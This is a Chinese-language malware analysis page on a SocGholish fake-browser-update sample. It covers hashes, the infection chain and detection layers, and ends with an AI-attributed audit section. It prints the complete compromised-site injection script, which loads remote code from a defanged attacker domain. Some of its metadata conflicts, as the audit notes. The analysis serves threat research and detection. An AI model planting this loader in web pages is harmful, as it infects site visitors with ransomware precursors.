---
type: sample-analysis
title: "Web 2026-03 SocGholish（FakeUpdates）被黑站点注入载荷（259 字节 OS:Win 标识 + var qwzx=true 动态拉取 dedicatedservicesusa[.]com 假浏览器更新实样）"
track: 其他用户行为诱骗
platform: Web
family: "SocGholish-FakeUpdates-JS"
sha256: b151cd35a8aa986bd6bd6f2148fd9ca37e2953e823d658c088923b49e87b4035
sample_date: "2026-03-02"
source_pool: live_malwarebazaar
sample_on_disk: true
local_sample_path: "C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/b151cd35a8aa986b/b151cd35a8aa986bd6bd6f2148fd9ca37e2953e823d658c088923b49e87b4035.js"
local_archive_path: "C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/raw/b151cd35a8aa986bd6bd6f2148fd9ca37e2953e823d658c088923b49e87b4035.zip"
parent_page: "wiki/[其他用户行为诱骗] Other User-Action Deception/[总览] 其他用户行为诱骗样本清单（非权限且非密码框类社工投递）.md"
attack_surface: ["compromised-site-injection", "fake-browser-update"]
coercion_mechanisms: ["fake-update-urgency-overlay"]
evasion_techniques: ["minimal-async-injection", "encoded-url-path"]
solvable_layers: ["HSDR", "page-tagger", "3B-Agent"]
parent_event: "wiki/[其他用户行为诱骗] Other User-Action Deception/[总览] 其他用户行为诱骗样本清单（非权限且非密码框类社工投递）.md"
deception_subtype: rat_loader_dropper
analysis_depth: deep_byte_verified
audit_verified_by: "claude-code/volcengine-deepseek-v4.1-flash"
audit_verdict: KEEP_VERIFIED
audit_date: 2026-12-07
---
# Web 2026-03 SocGholish（FakeUpdates）被黑站点注入载荷（259 字节 OS:Win 标识 + var qwzx=true 动态拉取 dedicatedservicesusa[.]com 假浏览器更新实样）

> 归属主线：`高危权限诱导` | 平台：`Web` | 家族：`SocGholish-FakeUpdates-JS` | 关联事件页：[[[事件] SocGholish FakeUpdates挂马假浏览器更新遭终局行动清理近1.5万站点]]

## 1. 样本基础档案与本地落盘索引

| 字段 | 取值 |
| --- | --- |
| **SHA-256（解压后实样）** | `b151cd35a8aa986bd6bd6f2148fd9ca37e2953e823d658c088923b49e87b4035` |
| **归档 SHA-256（MalwareBazaar）** | `b151cd35a8aa986bd6bd6f2148fd9ca37e2953e823d658c088923b49e87b4035` |
| **原始样本名 / 格式 / 体积** | `b151cd35a8aa986bd6bd6f2148fd9ca37e2953e823d658c088923b49e87b4035.js` / `js` / `259` bytes |
| **捕获时间 / 家族标签** | `2026-03-02` / `SocGholish` |
| **本地解压样本路径（永久留存）** | [b151cd35a8aa986bd6bd6f2148fd9ca37e2953e823d658c088923b49e87b4035.js](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/b151cd35a8aa986b/b151cd35a8aa986bd6bd6f2148fd9ca37e2953e823d658c088923b49e87b4035.js) |
| **本地原始加密归档（永久留存）** | [b151cd35a8aa986bd6bd6f2148fd9ca37e2953e823d658c088923b49e87b4035.zip](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/raw/b151cd35a8aa986bd6bd6f2148fd9ca37e2953e823d658c088923b49e87b4035.zip) |

## 2. 核心逆向发现与攻击手法剖析

2026-03-02 实时捕获的全球最大规模勒索前哨挂马集群 **`SocGholish`（TA569 / FakeUpdates）** 2026 春季活跃变体（仅 259 字节）。与第 45 波 `var ndsx=true` 变种对照可见，攻击者已将防重复加载标志位轮换为 **`var qwzx=true`**，动态向被黑合法站点 DOM 插入异步 `<script>` 标签指向 **`hxxps://clients[.]dedicatedservicesusa[.]com/49U5SZj3WiCH9wN71uUVa5H3A2uAsFEwjaZdJo64SzvBqA==`**，按浏览器 UA 与 Windows 环境实时渲染全屏高仿 Chrome/Edge 紧急更新页，诱骗下载并运行恶意 `.js`/`.zip` 加载器接入勒索软件团伙。

### 实测字节级取证证据
- 完整 259 字节注入脚本实证：`var qwzx=true;;(function(w,a,o,b,t){b=w.createElement(a);t=w.getElementsByTagName(a)[0];b.async=1;b.src=o;t.parentNode.insertBefore(b,t);})(document,'script','hxxps://clients[.]dedicatedservicesusa[.]com/49U5SZj3WiCH9wN71uUVa5H3A2uAsFEwjaZdJo64SzvBqA==');`。

## 3. 端到端诱骗与执行链条

正常浏览被入侵合法企业网站 -> 触发 `SocGholish` 动态注入脚本 -> 覆盖弹出高仿浏览器紧急更新提示 -> 诱导下载运行更新 `.js` 植入初始访问后门。

## 4. 端安全检测智能体分层检出映射（SG / HSDR / page-tagger / 3B-Agent）

- **可覆盖检测层**：`SG, page-tagger, HSDR, 3B-Agent`
- **分层检出与防御落地**：`page-tagger` 识别非官方浏览器站点动态弹出“Chrome/Edge 紧急更新下载 `.js`/`.zip`”高危诱骗 UI；`SG` 与 `HSDR` 阻断由浏览器下载目录双击运行的 WSH `.js` 派生 PowerShell。

---

<!-- CLAUDE_AUDIT_START -->
## 独立字节实证复核与静态边界（离线审计）

- **审计引擎与模型**：本地 Claude Code (`volcengine/deepseek-v4.1-flash`) · 零信任本地字节核验
- **复核结论**：`KEEP_VERIFIED`（置信度：`high`）
- **细分诱骗子类 (`deception_subtype`)**：`rat_loader_dropper`
- **静态分析深度 (`analysis_depth`)**：`deep_byte_verified`
- **诚实可解层级 (`solvable_layers`)**：`HSDR, page-tagger, 3B-Agent` — 无 SG 文本信号：259 字节仅注入外链脚本，不含任何诱导文案；假更新浮层需渲染后由 page-tagger 捕获。
- **落盘二进制精确校验**：`SHA-256 = b151cd35a8aa986bd6bd6f2148fd9ca37e2953e823d658c088923b49e87b4035` · [本地样本直达](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/b151cd35a8aa986b/b151cd35a8aa986bd6bd6f2148fd9ca37e2953e823d658c088923b49e87b4035.js)

**实证复核摘要**：样本为可完整字节核验的 259 字节 Web 注入器，符合 SocGholish/FakeUpdates 首阶段分流特征；假更新诱导浮层由远端脚本渲染，静态边界在于样本内无任何诱导文案或权限逻辑。

**本地磁盘实测证据锚点**：
- 259 字节 JS 首行 'OS: Win'，随后以 IIFE 执行 document.createElement('script') 并插入 hxxps://clients[.]dedicatedservicesusa[.]com/49U5SZ... 远程脚本。
- printable_ratio=1.0、SHA-256 与 MD 一致；除该 URL 外无其他行为串，ui_pwd_hits 与 has_pwd_input 均为空。

**自查纠偏记录（较旧版报告修正项）**：
- MD 称‘假浏览器更新实样’，但 259 字节内无任何更新诱导文案，诱导 UI 完全位于远端脚本。
- 目录归入高危权限诱导，字节层面却仅见外链加载器行为，未见权限申请/授予逻辑；家族归属为启发式推断。
<!-- CLAUDE_AUDIT_END -->
